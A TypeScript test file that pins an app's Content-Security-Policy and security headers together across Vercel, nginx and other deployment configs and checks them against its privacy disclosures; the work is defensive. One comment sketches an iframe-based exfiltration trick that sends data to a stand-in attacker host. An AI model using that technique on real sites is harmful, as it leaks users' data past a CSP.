// SPDX-License-Identifier: MPL-2.0
/**
 * Security headers must not drift between deployment paths.
 *
 * There are TWO places the same policy is expressed (SUSE assessment 2026-08, S2):
 *   1. vercel.json - the live hosted deployment (project rootDirectory
 *                                  is the repo root, so this is the one that ships)
 *   2. deploy/docker/nginx.conf - the self-hosted container
 *
 * There used to be a third, `shells/web/vercel.json`, for a build rooted at the web
 * shell instead. Nothing ever deployed from that root, so it was never exercised and
 * it had drifted (plan 155 Task 1.4 deleted it). Copies of a security control are
 * exactly how one of them silently loses a directive, which is why the test below
 * pins it deleted rather than trusting the next reader to know it was dead.
 * This test pins the two live copies together, and pins the directives that carry
 * the actual security value so a future edit cannot quietly drop one.
 *
 * Why the CSP is not strict: tool hooks run through `new Function` by design
 * (engine/src/runtime.ts), so `script-src` needs `unsafe-eval` and removing it
 * would break shipping tools. That is a documented, accepted residual risk. The
 * connect-src restricts fetch destinations. Fixed provider APIs do not
 * distinguish tenants, accounts or the purpose of a permitted request.
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { existsSync, readFileSync } from 'node:fs';
import { fileURLToPath } from 'node:url';
import { dirname, join } from 'node:path';

const ROOT = join(dirname(fileURLToPath(import.meta.url)), '..');
const read = (p: string): string => readFileSync(join(ROOT, p), 'utf8');

/**
 * The exact phrase a docs/privacy.md egress row uses to declare that its
 * crossing does not exist in the web app - only in the desktop apps (Send to
 * LinkedIn, plans/129 WP4b: LinkedIn's token endpoint requires a client secret,
 * which a web page cannot hold). Such a row is held to the OPPOSITE rule from
 * every other: its hosts must be ABSENT from the CSP. Mechanical on purpose -
 * a row that wants the exemption has to say those three words.
 */
const DESKTOP_ONLY = 'desktop apps only';

interface HeaderEntry { key: string; value: string }
interface VercelConfig { headers?: Array<{ source: string; headers: HeaderEntry[] }> }

/** The two rules that between them cover every path: the base policy everywhere but
 *  /any-site, and its twin there ("Allow pages from any site", plan 288). */
const BASE_SOURCE = '/((?!any-site(?:/|$)).*)';
const ANY_SITE_SOURCE = '/any-site(/.*)?';
/** The one frame-src the /any-site twin may carry: the desktop app's. */
const ANY_SITE_FRAME_SRC = "'self' blob: https: http://localhost:* http://127.0.0.1:*";

function vercelHeaders(path: string, index = 0): Record<string, string> {
  const cfg = JSON.parse(read(path)) as VercelConfig;
  const source = index === 0 ? BASE_SOURCE : ANY_SITE_SOURCE;
  const block = cfg.headers?.find(entry => entry.source === source);
  assert.ok(block, `${path} has no headers block ${index}`);
  assert.equal(block.source, index === 0 ? BASE_SOURCE : ANY_SITE_SOURCE, `${path} security headers must cover every path, in two complementary rules`);
  return Object.fromEntries(block.headers.map(h => [h.key, h.value]));
}

/** Split a CSP string into { directive: [sources] }. */
function parseCsp(csp: string): Record<string, string[]> {
  const out: Record<string, string[]> = {};
  for (const part of csp.split(';')) {
    const [name, ...src] = part.trim().split(/\s+/);
    if (name) out[name] = src;
  }
  return out;
}

const rootHeaders = vercelHeaders('vercel.json');
const anySiteHeaders = vercelHeaders('vercel.json', 1);
const nginx = read('deploy/docker/nginx.conf');

test('the second vercel.json stays deleted', () => {
  // A config nothing deploys from is a config nobody checks. This one shipped a
  // stale CSP for months while the root file moved on. If a web-shell-rooted
  // deployment is ever wanted again, add it back WITH a drift assertion here -
  // don't reintroduce an unwatched copy.
  assert.ok(
    !existsSync(join(ROOT, 'shells/web/vercel.json')),
    'shells/web/vercel.json is back - the live config is the ROOT vercel.json (project rootDirectory is the repo root)',
  );
});

test('/any-site is the base policy with a wider frame-src and nothing else, on every deployment', () => {
  // vercel.json sources are path-to-regexp patterns that read as plain regexes here
  // (no :params), so the two rules can be checked against real paths.
  const base = new RegExp(`^${BASE_SOURCE}$`), wide = new RegExp(`^${ANY_SITE_SOURCE}$`);
  for (const path of ['/', '/index.html', '/t/design', '/_app/a.js', '/info/x.html', '/any-sitex', '/any-site', '/any-site/', '/any-site/x']) {
    assert.notEqual(base.test(path), wide.test(path), `${path} must get exactly one policy`);
  }
  assert.equal(wide.test('/any-site/'), true);
  assert.deepEqual(Object.keys(anySiteHeaders), Object.keys(rootHeaders));
  for (const key of Object.keys(rootHeaders)) {
    if (key !== 'Content-Security-Policy') assert.equal(anySiteHeaders[key], rootHeaders[key], key);
  }
  const b = parseCsp(rootHeaders['Content-Security-Policy']!), w = parseCsp(anySiteHeaders['Content-Security-Policy']!);
  assert.deepEqual(Object.keys(w), Object.keys(b));
  for (const name of Object.keys(b)) if (name !== 'frame-src') assert.deepEqual(w[name], b[name], name);
  assert.equal(w['frame-src']!.join(' '), ANY_SITE_FRAME_SRC);
  assert.ok(!b['frame-src']!.includes('https:'), 'the base policy never frames any https page');
  // No other rule sets a CSP, so nothing can widen another path.
  const cfg = JSON.parse(read('vercel.json')) as VercelConfig;
  const withCsp = (cfg.headers ?? []).filter(h => h.headers.some(x => x.key === 'Content-Security-Policy')).map(h => h.source);
  assert.deepEqual(withCsp, [BASE_SOURCE, ANY_SITE_SOURCE]);
  // nginx (the container and the RPM) keys its CSP map on the original request URI.
  for (const conf of ['deploy/docker/nginx.conf', 'shells/web/rpm/lolly-web.nginx.conf']) {
    const text = read(conf);
    assert.match(text, /map \$request_uri \$lolly_csp \{/, conf);
    const m = text.match(/"~\^\/any-site\(\/\|\\\?\|\$\)"\s+"(default-src[^"]+)"/);
    assert.ok(m, `${conf} has no /any-site entry in its CSP map`);
    assert.equal(m![1], anySiteHeaders['Content-Security-Policy'], conf);
  }
});

test('nginx serves the same CSP as vercel', () => {
  // The CSP lives in a map block so the several include sites cannot disagree.
  const m = nginx.match(/default\s+"(default-src[^"]+)"/);
  assert.ok(m, 'nginx.conf has no $lolly_csp map with a default-src policy');
  assert.equal(m![1], rootHeaders['Content-Security-Policy']);
});

test('the nginx header snippet carries the same four headers as vercel', () => {
  const snippet = read('deploy/docker/security-headers.conf');
  const keys = [...snippet.matchAll(/add_header\s+([A-Za-z-]+)/g)].map(m => m[1]);
  assert.deepEqual(new Set(keys), new Set(Object.keys(rootHeaders)));
  // The values that are literals (not the $lolly_csp variable) must match exactly.
  for (const key of ['Referrer-Policy', 'X-Content-Type-Options', 'Permissions-Policy']) {
    const m = snippet.match(new RegExp(`add_header\\s+${key}\\s+"([^"]+)"`));
    assert.ok(m, `${key} missing from security-headers.conf`);
    assert.equal(m![1], rootHeaders[key]);
  }
});

test('every nginx location that sets its own add_header re-includes the snippet', () => {
  // nginx DROPS inherited add_header directives in any location that declares one
  // of its own - the single most common way a header silently stops shipping.
  const locations = [...nginx.matchAll(/location\s+=?\s*([^\s{]+)\s*\{([^}]*)\}/g)]
    .map(m => ({ path: m[1] ?? '', body: m[2] ?? '' }));
  const offenders = locations
    .filter(l => /add_header/.test(l.body))
    .filter(l => !/include\s+\/etc\/nginx\/security-headers\.conf/.test(l.body))
    .map(l => l.path);
  assert.deepEqual(
    offenders, [],
    `these nginx locations set add_header without re-including security-headers.conf, so they ship without security headers: ${offenders.join(', ')}`,
  );
});

test('the snippet is copied into the image and kept out of auto-included conf.d', () => {
  const dockerfile = read('deploy/docker/web.Dockerfile');
  assert.match(dockerfile, /COPY\s+deploy\/docker\/security-headers\.conf\s+\/etc\/nginx\/security-headers\.conf/);
  // conf.d/*.conf is auto-included at http level by stock nginx; this file is
  // meant to apply only where it is explicitly included.
  assert.doesNotMatch(dockerfile, /security-headers\.conf\s+\/etc\/nginx\/conf\.d\//);
});

test('nginx mirrors every vercel clean-URL rewrite to a /view/*.html page', () => {
  // The self-hosted container (and the RPM) must resolve the same clean URLs
  // (/start, /batch, /verify, /tools …) to the same pre-rendered view the hosted
  // deployment does. On Vercel that is a rewrite; in nginx it is a
  // `location = /x { try_files /view/x.html =404; }`. Nothing pinned the two
  // together, so 11 of 16 routes had drifted: a request for /start on any
  // self-host fell through to the SPA shell instead of /view/start.html. This
  // asserts the maps are identical in BOTH directions - a new view route added to
  // vercel.json now fails here until nginx.conf mirrors it, and a stale nginx
  // alias with no vercel rewrite fails too.
  interface Rewrite { source: string; destination: string }
  const cfg = JSON.parse(read('vercel.json')) as { rewrites?: Rewrite[] };
  const vercelViews = new Map<string, string>();
  for (const r of cfg.rewrites ?? []) {
    if (/^\/view\/[^\s]+\.html$/.test(r.destination)) vercelViews.set(r.source, r.destination);
  }
  assert.ok(vercelViews.size >= 5, 'expected vercel.json to rewrite several clean URLs to /view/*.html');

  const nginxAliases = new Map<string, string>();
  for (const m of nginx.matchAll(/location\s+=\s*([^\s{]+)\s*\{([^}]*)\}/g)) {
    const dest = (m[2] ?? '').match(/try_files\s+(\/view\/[^\s]+\.html)\b/);
    if (dest) nginxAliases.set(m[1] ?? '', dest[1]!);
  }

  const sort = (x: Map<string, string>): Record<string, string> =>
    Object.fromEntries([...x].sort(([a], [b]) => a.localeCompare(b)));
  assert.deepEqual(
    sort(nginxAliases), sort(vercelViews),
    'deploy/docker/nginx.conf clean-URL aliases have drifted from the vercel.json /view/*.html rewrites',
  );
});

test('the directives that carry the security value are present', () => {
  const csp = parseCsp(rootHeaders['Content-Security-Policy']!);

  // Connections require exact listed origins; fixed APIs do not scope accounts.
  assert.ok(csp['connect-src'], 'connect-src missing - the whole point of this CSP');
  assert.ok(csp['connect-src'].every(source => !source.includes('*') && source !== 'https:'), 'connect-src requires exact destinations');
  assert.ok(csp['connect-src'].includes("'self'"));

  // Free wins with no compatibility cost.
  assert.deepEqual(csp['object-src'], ["'none'"]);
  assert.deepEqual(csp['base-uri'], ["'none'"]);
  assert.ok(csp['frame-ancestors'], 'frame-ancestors missing (clickjacking)');
  assert.ok(!csp['frame-ancestors'].includes('*'), 'frame-ancestors must not be a wildcard');

  // frame-src acts as an EXFILTRATION directive in this policy, not just a framing one. An
  // injected script cannot fetch to an arbitrary host (connect-src), but it can
  // append <iframe src="https://attacker/?d=…"> and the browser makes that
  // request - so a scheme-wide `https:` grant would hand back everything
  // connect-src is holding, which is this policy's entire stated value. The cost
  // of keeping it closed is community/url-shot's live composer preview, whose
  // capture path runs in the extension/desktop shell anyway. Design's web page boxes
  // (plan 288 D2) add NAMED players and public reference sources, so
  // a URL to them cannot be read back by whoever wrote it; any site that runs
  // author-written code (CodePen, StackBlitz) stays out, because it would reopen the
  // channel this comment describes. engine/src/web-embed.ts HOSTED_FRAME_ORIGINS is
  // the list, and tests/web-embed.test.ts pins the two together.
  for (const dir of ['frame-src', 'child-src', 'worker-src'] as const) {
    assert.ok(csp[dir], `${dir} missing`);
    assert.ok(!csp[dir].includes('https:'), `${dir} must not carry a scheme-wide https: grant - it bypasses connect-src`);
    assert.ok(!csp[dir].includes('*'), `${dir} must not be a wildcard`);
  }
  assert.ok(!csp['img-src']?.includes('https:'), 'img-src must not carry a scheme-wide https: grant');

  // Referrer-Policy acts as a privacy control in this app, not only a security one: a tool URL
  // encodes every input value (docs/url-mode.md), so a Referer header would leak
  // the user's content to any third-party host they opt into contacting.
  assert.equal(rootHeaders['Referrer-Policy'], 'no-referrer');
  assert.equal(rootHeaders['X-Content-Type-Options'], 'nosniff');
  // Lolly's own pages may ask for a location, for Street Map's button. A framed page may not.
  assert.equal(rootHeaders['Permissions-Policy'], 'camera=(self), microphone=(self), display-capture=(self), geolocation=(self)');
});

test('every deployment sends the same Permissions-Policy', () => {
  for (const file of ['deploy/docker/public.caddy', 'deploy/helm/profiles/sovereign/files/public.caddy', 'deploy/yunohost/conf/security-headers.inc', 'shells/web/rpm/lolly-web-security-headers.conf', 'docs/deployment.md'])
    assert.ok(read(file).includes(rootHeaders['Permissions-Policy']!), file);
});

test('a location is read in one place, which rounds it and waits for a press', () => {
  // The header allows the whole origin, so this holds the app and every tool to the one reader.
  const readers = execFileSync('git', ['grep', '-lE', 'getCurrentPosition|watchPosition', '--', 'shells/web/src', 'community', 'engine/src', 'packages'], { cwd: ROOT, encoding: 'utf8' })
    .split('\n').filter((f) => f && !f.endsWith('.test.ts') && !f.includes('/vendor/'));
  assert.deepEqual(readers, ['shells/web/src/lib/view-controls.ts']);
});

test('script-src carries unsafe-eval WITH the reason recorded, not by accident', () => {
  const csp = parseCsp(rootHeaders['Content-Security-Policy']!);
  assert.ok(
    csp['script-src']?.includes("'unsafe-eval'"),
    "script-src must keep 'unsafe-eval' - tool hooks use new Function; removing it breaks shipping tools",
  );
  // If someone ever sandboxes hooks (the planned mitigation in the residual-risk
  // register), this assertion is the reminder to revisit the whole policy.
  assert.match(nginx, /new Function|hooks run via/i, 'nginx.conf must explain why unsafe-eval is present');
});

test('script-src carries blob: for cached tool scripts, on every copy', () => {
  for (const [where, csp] of [['vercel', rootHeaders['Content-Security-Policy']], ['vercel /any-site', anySiteHeaders['Content-Security-Policy']]] as const) {
    assert.ok(parseCsp(csp!)['script-src']?.includes('blob:'), `${where} script-src must keep blob: (cached tool scripts)`);
  }
  for (const m of nginx.matchAll(/script-src ([^;]+);/g)) {
    assert.ok(m[1]!.split(/\s+/).includes('blob:'), 'nginx script-src must keep blob: (cached tool scripts)');
  }
});

test('every host docs/privacy.md discloses is ALLOWED by the CSP', () => {
  // The direction that bites hardest. An egress host the app really uses, missing
  // from the policy, is a feature that works everywhere except the deployed build
  // - and it fails in the browser console, where nobody is looking. The ICC press
  // profiles (registry.color.org) were exactly this: documented, shipping, and
  // absent from the first draft of the policy.
  const privacy = read('docs/privacy.md');
  const csp = rootHeaders['Content-Security-Policy']!;
  // Hosts named in backticks in the egress table, LINE BY LINE - because a row
  // saying "desktop apps only" (Send to LinkedIn, plans/129 WP4b) is making the
  // opposite promise about the web app, and is checked as such below.
  const hostsIn = (text: string): string[] =>
    [...text.matchAll(/`(?:\*\.)?([a-z0-9-]+(?:\.[a-z0-9-]+)+)`/g)]
      .map(m => m[1] ?? '')
      .filter(h => /\.(com|org|net|io|dev|tools)$/.test(h))
      .filter(h => !h.endsWith('lolly.tools'));   // first-party, covered by 'self'
  const lines = privacy.split('\n');
  const configuredOnly = new Set(lines.filter(l => l.includes('configured storage origins')).flatMap(hostsIn));
  const desktopOnly = new Set(lines.filter(l => l.includes(DESKTOP_ONLY)).flatMap(hostsIn));
  const declared = lines.filter(l => !l.includes(DESKTOP_ONLY)).flatMap(hostsIn)
    .filter(h => !desktopOnly.has(h) && !configuredOnly.has(h));
  assert.ok(declared.length >= 3, 'expected the egress table to name hosts in backticks');
  for (const host of new Set(declared)) {
    const wildcard = host.replace(/^[a-z0-9-]+\./, '*.');
    assert.ok(
      csp.includes(host) || csp.includes(wildcard),
      `docs/privacy.md says the app contacts ${host}, but the CSP does not allow it - that feature is broken on any deployment serving these headers`,
    );
  }
  // The new invariant, not a weakening of the old one: a desktop-only crossing
  // must be UNREACHABLE from the web app, so its hosts have to be missing from
  // the policy. Adding one to the CSP without moving the row fails here.
  assert.ok(desktopOnly.size >= 2, 'the desktop-only row names its hosts in backticks');
  for (const host of desktopOnly) {
    const wildcard = host.replace(/^[a-z0-9-]+\./, '*.');
    assert.ok(
      !csp.includes(host) && !csp.includes(wildcard),
      `docs/privacy.md says ${host} is reached by the desktop apps only, but the web CSP allows it`,
    );
  }
});

test('every third-party host in the CSP is one the privacy notice discloses', () => {
  // P1: the disclosure and the policy must agree. A new host in connect-src that
  // docs/privacy.md does not list is an undisclosed third-party contact.
  const csp = parseCsp(rootHeaders['Content-Security-Policy']!);
  const hosts = new Set<string>();
  for (const sources of Object.values(csp)) {
    for (const s of sources) {
      if (s.startsWith('https://')) hosts.add(s.replace('https://', '').replace(/^\*\./, ''));
    }
  }
  const privacy = read('docs/privacy.md');
  for (const host of hosts) {
    const family = host.split('.').slice(-2).join('.'); // somafm.com, googleapis.com…
    const named = privacy.includes(host)
      || privacy.includes(family)
      || (/google/.test(family) && /Google Font/i.test(privacy))
      || (/somafm/.test(family) && /radio/i.test(privacy));
    assert.ok(named, `CSP allows ${host} but docs/privacy.md never discloses it`);
  }
});

test('delivery processor disclosure identifies current hosts and the unactivated edge boundary', () => {
  const privacy = read('docs/privacy.md');
  assert.match(privacy, /## Delivery hosts and processors/);
  for (const host of ['lolly.tools', 'lolly.ing']) {
    const row = privacy.split('\n').find(line => line.startsWith(`| ${host} |`));
    assert.ok(row, `Missing delivery processor row for ${host}`);
    assert.match(row, /UpCloud hosting/);
    assert.match(row, /Frankfurt, Germany/);
  }
  const modelHost = privacy.split('\n').find(line => line.startsWith('| lolli.li |'));
  assert.ok(modelHost, 'Missing separate model object-storage processor row');
  assert.match(modelHost, /UpCloud Managed Object Storage/);
  assert.match(modelHost, /Frankfurt, Germany/);
  assert.match(modelHost, /europe-2/);
  assert.match(privacy, /No third-party CDN is activated/);
  assert.match(privacy, /Before adding any CDN or external model host/);
  assert.match(privacy, /jurisdictions, metadata received, retention/);
  assert.match(privacy, /Optional principal-bound MCP download links/);
  assert.match(privacy, /same caller's bearer is required/);
  assert.match(privacy, /300 seconds/);
  assert.match(privacy, /Private workspace responses bypass shared caches/);
  assert.doesNotMatch(privacy, /hosting is Vercel|Vercel's platform default/);
});

test('optional restricted MCP disclosure names the processor before activation and preserves private output boundaries', () => {
  const privacy = read('docs/privacy.md');
  const row = privacy.split('\n').find(line => line.startsWith('| mcp.lolly.tools |'));
  assert.ok(row, 'The separate restricted hostname must be disclosed before activation');
  assert.match(row, /Planned optional authenticated MCP/);
  assert.match(row, /UpCloud hosting/);
  assert.match(row, /Frankfurt, Germany/);
  assert.match(row, /same hosting processor/);
  assert.match(row, /Activation pending/);
  const flow = privacy.split('**Optional principal-bound MCP download links.**')[1]?.split('## Infrastructure logs')[0];
  assert.ok(flow, 'Private result handling needs its own bounded disclosure');
  const text = flow.replace(/\s+/g, ' ');
  for (const pattern of [/off by default/, /anonymous gateway .*inline results and never issues these links/,
    /authenticated, single-replica/, /validated bearer from the render call/, /expires within 300 seconds/,
    /gateway memory/, /private temporary files/, /pruned after expiry/, /clean shutdown/,
    /restart invalidates existing links/, /Daily CPU and decoded-byte budgets/,
    /private, no-store/, /Referrer-Policy: no-referrer/, /activation is pending/,
    /no third-party CDN/]) assert.match(text, pattern);
  assert.doesNotMatch(privacy, /MCP download links are held in this release/);
});
